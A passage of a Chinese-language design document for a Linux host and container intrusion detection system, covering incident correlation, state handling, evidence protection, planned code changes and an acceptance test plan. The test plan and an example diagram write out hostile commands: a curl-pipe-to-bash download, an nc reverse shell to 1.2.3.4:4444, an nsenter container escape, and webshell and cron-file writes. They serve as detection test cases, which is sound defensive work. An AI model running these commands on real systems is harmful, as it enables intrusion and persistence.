- 同 `HostID + ContainerKey`，时间差 ≤ `incident_window`（默认 60s），且用户/父进程/远端 IP/文件路径有交集。

不合并：不同容器、不同服务进程、宿主机与容器、不同时间窗且无关联的新攻击链。

#### 5.4.2 三次独立攻击 = 三个 Incident

```
Nginx 容器（CorrelationKey 固定）
  ├─ 10:00 攻击 A：sh → curl → 写 cron  → IncidentID A（事件链）
  └─ 14:00 攻击 B：sh → 反弹 1.2.3.4:4444 → IncidentID B（独立）
```

- `IncidentID = inc-<hash(CorrelationKey + entryEventID)>`，每个攻击链唯一；
- 两次攻击通过相同 `CorrelationKey` 在服务端关联展示（"同一容器历史入侵 2 次"），但告警、状态、处置各自独立；
- 容器重建后 `ContainerKey` 不变 → 历史仍可按 CorrelationKey 串起来；`ContainerID` 只作为事件上下文。

#### 5.4.3 入口选择

```
1. entry 规则命中且链上有服务进程 → 该信号为入口，ServiceProc = 最近服务进程。
2. entry 规则但无服务父进程 → 仍作入口，标记 service_unknown，分数 -10。
3. self/file/net 规则命中（服务进程自身行为）→ 入口即该服务进程本身，EntryProc = ServiceProc。
4. behavior 规则命中：同组已有 Incident → 追加时间线；否则父链有服务进程则提升为入口，否则记观察池。
5. 同链多个 entry → 取最早者作 EntryRule；后续更高分入口可提升 Severity，但 IncidentID 不变。
```

#### 5.4.4 指纹与事件记录

- **事件指纹（去重）**：`fp = hash(ruleID | pattern | ProcessKey | normalize(object))`，其中 object 为文件路径/远端 IP:端口/命令骨架（去掉 IP、端口、时间戳、随机后缀、长 Base64、Token 值）。
- **EventID**：`<source>-<hash(fp | eventTimeMs | seq)>`，每次发生一个 EventID，服务端按 EventID 幂等，**同一 EventID 不允许重复入库**。
- **重复执行**：同一 fp 在 `dedup_window`（5 分钟）内重复触发不新开 Incident，但**每次发生都保留 EventID、时间、证据**（`Signals` 追加，`Count++`）；窗口外再次触发按新 Incident 处理或按策略重新上报。
- **Incident 指纹**：仅用于服务端辅助合并/展示，不参与"长期身份"。

### 5.5 状态机（Open / Ongoing / Quiet / Unknown / Closed）

| 状态 | 含义 | 进入条件 |
|---|---|---|
| **Open** | 已发现，等待处理 | 新 Incident 创建 |
| **Ongoing** | 相关攻击行为仍在发生 | 同 Incident 窗口内出现新的关联信号，或关联进程仍存活且有活动 |
| **Quiet** | 暂时没有后续行为，尚未确认解决 | 采集完整且连续 `quiet_after`（默认 15 分钟/3 轮）无新关联信号 |
| **Unknown** | 当前采集不完整，无法判断 | 采集源降级/不可用、Agent 离线、容器暂时消失、Docker API 不可用、`/proc` 读取失败、权限不足 |
| **Closed** | 明确处置或人工确认关闭 | 人工关闭（API/页面）或服务端收到明确的处置/修复确认 |

规则：

- **容器消失 ≠ 攻击结束；进程退出 ≠ 入侵已修复**；这两种情况只能进入 `Quiet` 或 `Unknown`，绝不 `Closed`。
- `Unknown` 恢复后按最新采集结果回到 `Ongoing/Quiet`；`Quiet` 再次出现关联信号 → `Ongoing`。
- `Closed` 只能人工/显式处置触发，关闭时记录 `ClosedBy`、`ClosedAt`、原因。
- 服务端持久化所有状态变化历史（`state_history[]`），便于审计。

### 5.6 限流与证据保护

- **Critical / High 事件不允许丢弃**，即使超过 `max_events_per_container_per_min` 也全部保留证据并上报（或增量上报）。
- 重复事件聚合：保留 `first_seen`、`last_seen`、`count`、`event_ids[]`（超长时保留前 N 个 + 溢出计数）、每条发生的 `time` 与脱敏证据。
- 超出阈值时生成"高频行为聚合"记录，包含 `throttled_count` 与被聚合事件数，不删原始高危证据。
- 限流只影响展示频率，不影响入库与证据完整性；`lost_events` 只统计采集源溢出，不统计主动聚合。

### 5.7 脱敏与证据

- 统一 `behavior.Redact(cmdline)`：`password/passwd/pwd/secret/token/api_key/authorization/credential/private_key` 等参数值、`mysql -pPASS`、`sshpass -p`、环境变量赋值、HTTP Header、长 Base64/hex 串替换为 `***`。
- 证据结构：`cmdline`（脱敏）、`exe`、`cwd`、`parent_chain`、`file path + operation`、`remote ip:port + proto`、`socket inode`、`uid/euid`、`container`。
- 不采集环境变量值；不保存文件内容，只保存路径、操作、大小、可选 hash（P1）。

### 5.8 容器基线安全约束

- 学习期**照常执行全部高危规则**；基线只用于降低 `BEH-012/004/016` 等普通信号的等级（−15），**不允许抑制** BEH-006/011/014/018/021/024/027/028 等高危规则。
- 基线优先来自可信部署配置（容器启动命令/镜像默认进程画像），首次观察仅作补充；基线写入 `<state-dir>/container-baseline.json` 并记录自身 hash，变更时产生审计信号。
- 基线 key 为 `ContainerKey`（不含 ContainerID），容器重建沿用同名基线，避免每次重建出现学习空窗。
- 白名单精确到 `rule + 主机/容器名 + 进程关系/命令模式`，不支持镜像 Tag 通配；命中降级为 `low` 并保留审计记录，不丢弃。

### 5.9 服务端与展示

- 存储：
  - `data/incidents/<agent>.json`：每主机一个文件，保留最近 200 条 Incident（含 `signals[]`、`network[]`、`files[]`、`state_history[]`）；不因容器删除/重建清理；Closed 记录保留 90 天（可配）。
  - `data/events/`（可选）：高危事件明细按天分片，用于证据追溯。
- API：
  - `POST /api/v1/agent/incident`：接收 `IntrusionNode` 增量（新建/追加信号/状态变化），按 `incident_id` 幂等、按 `event_id` 去重；
  - `GET /api/v1/incidents?state=&severity=&agent=&container=&q=`；
  - `GET /api/v1/incidents/{id}`：完整时间线；
  - `POST /api/v1/incidents/{id}/close`：人工关闭（记录操作人与原因）。
- `HostState` 增加 `ActiveIncidents`、`UnknownIncidents`、`CollectDegraded`、`LastIncidentAt`。
- Web：
  - 总览顶部"入侵节点"区块：按严重度/状态排序，显示 `服务进程 → 入口行为 → 后续链`、容器名、时间、分数、状态；
  - 主机详情：采集健康状态条（各采集源 ok/degraded/unavailable）、入侵节点时间线（信号、文件事件、网络事件、证据）；
  - 同一 CorrelationKey 的多次入侵折叠展示"历史入侵 N 次"。

---

## 6. 文件级改动清单

| 文件 | 改动 |
|---|---|
| `internal/behavior/behavior.go` | `Proc` 扩展（PGID/Session/EUID/Container/LastSeen）；`Collect` 支持 PID 集合过滤；`Engine` 墓碑表（`ProcessKey`）；`buildChain` 回查墓碑 |
| `internal/behavior/collector.go`（新增） | `ContainerWatcher` 容器 1–2s 采集；`ExecSource` 接口；负载退避与降级标记 |
| `internal/behavior/audit.go`（新增） | auditd 日志 tail + 解析：`EXECVE`/`SYSCALL`/`PATH`/`CWD`/`PROCTITLE`/`SOCKADDR`；产出 `ExecEvent`、`FileEvent`、`NetEvent`；规则模板生成与检测（`sentinel_exec`/`sentinel_file`/`sentinel_net`） |
| `internal/behavior/ebpf.go`（新增，build tag `ebpf`） | 可选 eBPF 采集（exec/openat/connect），不进入默认构建 |
| `internal/behavior/filewatch.go`（新增） | 高价值路径配置、操作归一化（create/write/unlink/rename/chmod）、成功/尝试区分 |
| `internal/behavior/netwatch.go`（新增） | NetEvent 归一化、方向判定、与 `/proc/net` 快照合并校验 |
| `internal/behavior/procstate.go`（新增） | 服务进程 `maps/fd/status` 快照与 diff（新库、匿名可执行映射、身份变化） |
| `internal/behavior/health.go`（新增） | 各采集源健康状态、`lost_events`、`last_success`、降级判定 |
| `internal/behavior/context.go`（新增） | `ProcessKey` 构造、容器归属（调用 `containers.ResolveCgroup`）、服务角色判定、socket 反查 |
| `internal/behavior/rules.go`（新增） | 规则注册表、固定 ID、入口/行为/自身/文件/网络/健康分类、多信号评分 |
| `internal/behavior/patterns.go` | pattern 名称与规则 ID 映射；补充提权/持久化/横向/隧道/逃逸/Web 目录写入特征 |
| `internal/behavior/incident.go`（新增） | 聚合、入口选择、`CorrelationKey`、`IncidentID`、`EventID`、去重窗口、限流聚合 |
| `internal/behavior/redact.go`（新增） | 命令行/证据脱敏 |
| `internal/containers/containers.go` | 导出 `ResolveCgroup`/`ResolvePID`；抽出 `parseNetTable`；`ContainerKey` 生成 |
| `internal/model/agent.go` | 新增 `ProcessKey`、`ExecEvent`、`FileEvent`、`NetEvent`、`ProcState`、`Signal`、`IntrusionNode`、`CollectStatus`；`BehaviorEvent` 兼容保留 |
| `internal/model/anomaly.go` | `AnomalyRecord` 增加 `IncidentID/CorrelationKey/State/Score/DataComplete/StateHistory`；`Heartbeat` 增加 `CollectStatus` |
| `internal/agent/agent.go` | 接入容器 watcher、audit source、ProcState 采集、Incident Builder；心跳带 `CollectStatus` |
| `internal/agent/anomaly.go` | `Tracker` 区分 finding 与 incident 语义；`EventID` 生成；`Unknown` 不 resolve；状态机改造；限流不丢高危 |
| `internal/agent/incident.go`（新增） | 本地 Incident 状态持久化（`incidents.json`）、跨轮追加、Quiet/Unknown 判定、人工关闭同步 |
| `internal/server/anomaly_store.go` | Incident 存储、`event_id` 幂等、信号追加、状态历史、保留策略 |
| `internal/server/server.go` | 新增 `/api/v1/agent/incident`、`/api/v1/incidents*`、关闭接口 |
| `internal/web/index.html` | 入侵节点面板、时间线、采集健康状态条、历史入侵折叠 |
| `internal/config/config.go`、`config.yaml` | 新增 `behavior:` 与 `audit:` 配置段：采集间隔、墓碑 TTL、窗口、去重窗口、限流阈值、监控路径、白名单、基线开关；`service_roles:` 显式缩进块（兼容精简 YAML 子集）配置精确服务角色与 ≤30 天短期例外，加载时校验并计算规范化摘要 |
| `internal/behavior/servicepolicy.go`（新增） | 服务角色例外评估：默认只观察，不自动加白；命中精确且未过期例外仅降一级/扣 20 分并保留 `service_role_exception` 证据；BEH-029/032/033 永不降级 |
| `internal/agent/service_role_audit.go`（新增） | 服务角色策略版本/摘要状态持久化与配置变更审计（产生 BEH-029 事件） |
| `internal/config/trust.go`（新增） | Ed25519 配置分离签名校验（先验签再解析）、`config_version` 单调防回滚与同版本内容变化检测、信任状态原子持久化 |
| `internal/server/anomaly_store.go`、`store.go` | 服务端 Agent 身份与主机 `machine_id` 绑定；不一致拒绝更新并标记 `identity_state=mismatch` |
| `deploy/` | 新增 auditd 规则模板 `sentinel-audit.rules` 与安装说明 |
| `internal/agent/anomaly_test.go`、`behavior/*_test.go`、`server/server_test.go` | 新增场景测试（第 8 节） |

---

## 7. 实施阶段

### P0（必须先完成，约 3–4 周）

1. 统一事件模型（`ExecEvent` / `FileEvent` / `NetEvent` / `ProcState`）与 `ProcessKey`，修复 PID 复用。
2. 容器归属 + 父链墓碑 + 服务角色识别。
3. `EventID` / `CorrelationKey` / `IncidentID` 分层；同容器两次独立攻击两个 Incident。
4. Incident 状态机（Open/Ongoing/Quiet/Unknown/Closed）+ 采集健康状态（心跳上报）+ 禁止采集失败自动关闭。
5. 命令行与证据脱敏。
6. 服务进程敏感文件操作检测（auditd 文件事件 + BEH-021/027/028/030）。
7. 实时网络连接事件采集（auditd connect + BEH-022）。
8. 限流不丢 Critical/High 证据；重复事件聚合保留 EventID 列表。
9. 服务端 Incident 存储/API/页面时间线。

**P0 验收**：见第 8 节场景 1–16。

### P1（核心能力增强，约 3–4 周）

1. eBPF 进程/文件/网络事件采集（独立 build tag，可选启用）。
2. 服务进程异常动态库/模块加载与可执行内存映射检测（BEH-023/024/025）。
3. MySQL、Redis 等数据库专项行为规则（BEH-026）。
4. 服务进程角色画像完善（含 Web/DB/中间件业务目录）。
5. 采集源健康指标完善与告警（BEH-029 阈值、降级面板）。

**P1 验收**：见第 8 节场景 17–23。

### P2（进一步增强）

1. 外联目标基线（正常业务外联学习）。
2. 内存马/无文件深度检测（maps 匿名可执行段 + memfd + 行为链）。
3. 数据库审计日志接入（SQL 级行为）。
4. 多主机攻击链关联（为横向追踪做准备）。
5. 更完善的风险评分模型。
6. 事件证据防篡改与远端归档（追加写日志 + 哈希链/远端转发）。

---

## 8. 测试计划（验收场景）

| # | 场景 | 预期 |
|---|---|---|
| 1 | 宿主机 nginx 派生 `bash -c id` | 生成入侵节点，入口 BEH-001，链 `nginx → bash`，分数按多信号计算（非默认 Critical） |
| 2 | 容器内 php-fpm 派生 `sh -c "curl http://x/a.sh \| bash"` | 节点带容器名/镜像，入口 BEH-012，后续 BEH-002/BEH-006 合并同一节点，组合后升级 Critical |
| 3 | 容器内 `nc -e /bin/sh 1.2.3.4 4444` 1 秒内退出 | auditd/1s 采集捕获，入口 BEH-006/BEH-014，带远端 IP |
| 4 | 同一命令连续执行 3 次 | 同一 Incident 下 3 个 EventID、Count=3，5 分钟窗口内不重复开节点，证据全部保留 |
| 5 | 父进程 `sh` 先退出，子进程 `curl` 仍存活 | 墓碑还原父链，入口定位到服务进程 |
| 6 | 两个容器执行相同命令 | 两个独立 Incident，容器归属各自正确 |
| 7 | 容器停止/删除 | 状态 `unknown`，不 Closed，证据保留 |
| 8 | Docker API 不可用、`/proc` 部分不可读 | 心跳 `collect_degraded=true`，相关 Incident `unknown`，不自动关闭 |
| 9 | 容器正常 entrypoint `sh -c "exec app"` | 不产生 BEH-012 误报（基线/入口包装链识别） |
| 10 | 容器内 `nsenter --target 1 --mount ...` | BEH-018 Critical，入口带容器上下文 |
| 11 | `mysql -pSecret123`、`curl -H "Authorization: Bearer abc"` | 上报脱敏为 `***` |
| 12 | 同一容器上午/下午各一次独立攻击 | 两个独立 IncidentID，同一 CorrelationKey，页面可关联展示历史 2 次 |
| 13 | 宿主机与容器执行相同命令 | 分别生成节点，互不合并 |
| 14 | 200 容器 + 1s 容器采集 | 单轮耗时 <100ms，超阈值自动退避并标记降级 |
| 15 | auditd 未配置/停止 | 自动降级为快照源，状态标注 `unavailable`，不报错、不静默 |
| 16 | 基线学习期内发生反弹 Shell | 仍然产生高危告警（基线不抑制高危规则） |
| 17 | MySQL 进程直接写 `/etc/cron.d/x` | FileEvent 捕获，BEH-021/BEH-028，定位 mysqld，不依赖 shell |
| 18 | PHP-FPM 直接写 web 目录 `shell.php` | FileEvent 捕获，BEH-027，入口 php-fpm |
| 19 | Nginx 建立毫秒级外部短连接 | NetEvent 捕获，BEH-022，带远端 IP:端口 |
| 20 | Java 进程运行期加载 `/tmp/lib.so` | ProcState maps diff 触发 BEH-023 |
| 21 | Redis 加载异常模块 | BEH-026，maps 新增 `.so` + 数据目录写入证据 |
| 22 | PID 被系统复用 | 旧进程与新进程不合并（`ProcessKey` 含 StartTime） |
| 23 | 高危事件超过限流阈值 | 全部 Critical/High 事件仍入库，聚合记录含 first/last/count/event_ids |
| 24 | 采集源失效期间原 Incident | 状态 `unknown`，不 `quiet`、不 `closed` |
| 25 | 采集源恢复后 | 按最新采集回到 `ongoing` 或 `quiet`，状态历史完整 |
| 26 | 人工关闭 Incident | 状态 `closed`，记录操作人/时间/原因，证据仍可查 |

**测试夹具**：扩展 `tools/genfixture` 生成带容器 cgroup 的 `/proc` 夹具；用 `httptest` 在 unix socket 模拟 Docker API；用临时目录模拟 `/var/log/audit/audit.log`（含 execve/openat/connect 样例）；服务进程 maps/fd 夹具。

---

## 9. 风险与边界

| 风险 | 应对 |
|---|---|
| auditd 未安装/规则未配置 | 自动探测并降级，状态显式标注；提供 `deploy/sentinel-audit.rules` 安装说明；不因缺少 auditd 阻断主流程 |
| auditd 日志量大/解析延迟 | 只 tail 增量、按 key 过滤（`sentinel_*`）、按事件号聚合；单源队列上限 + 溢出计数；eBPF 作为后续替代 |
| 1s 容器采集 CPU 开销 | 只扫容器 PID、字段最小化；耗时阈值退避；容器数/PID 数封顶；`--container-interval` 可调 |
| 服务进程 maps/fd 扫描开销 | 只对服务角色进程，每进程 maps 1MB / fd 512 上限，diff 只保留变化 |
| 容器 entrypoint/健康检查误报 | 入口包装链识别 + 基线降级（不抑制高危） |
| 基线被污染绕过检测 | 基线只降级；高危规则永远执行；基线文件 hash 审计；白名单精确匹配 |
| 限流导致证据丢失 | 高危不丢弃；聚合保留 EventID/时间/计数；`lost_events` 仅统计采集溢出 |
| 父链墓碑内存增长 | TTL 5 分钟 + 5000 条 LRU |
| 攻击者篡改本地状态/日志 | 状态文件追加写 + 自身 hash；心跳携带活动节点数可发现回退；P2 远端归档 |
| 命令行/证据敏感信息 | 统一脱敏函数 + 单测覆盖；不存环境变量值、不存文件内容 |

---

## 10. 与 v1.0 的关系

本方案不推翻 v1.0，保留其进程采集架构、统一 `ExecEvent`、父子链、容器归属、Incident 聚合、指纹与状态机、服务端存储与前端时间线；在其上补齐 v1.1 的八项内容：

1. 服务进程自身行为检测（BEH-021~026）；
2. 独立文件操作事件（FileEvent）与网络连接事件（NetEvent）；
3. 物理机/虚机/容器统一检测逻辑（虚机独立 Agent）；
4. `ProcessKey` 进程身份唯一性；
5. `EventID` / `CorrelationKey` / `IncidentID` 分离；
6. 采集健康状态与降级显式上报；
7. 高危事件证据保护（限流不丢）；
8. 基线学习期安全控制（基线不绕过检测）。

**最终产品定位：Linux 主机与运行环境入侵行为检测系统。** 核心能力是及时发现：哪个服务可能被利用、哪个进程执行了异常操作、哪个文件被异常修改、哪个进程建立了可疑连接、发生在哪台主机/虚机/容器、完整攻击链是什么、当前采集是否完整、已发现的攻击是否真正得到处理。
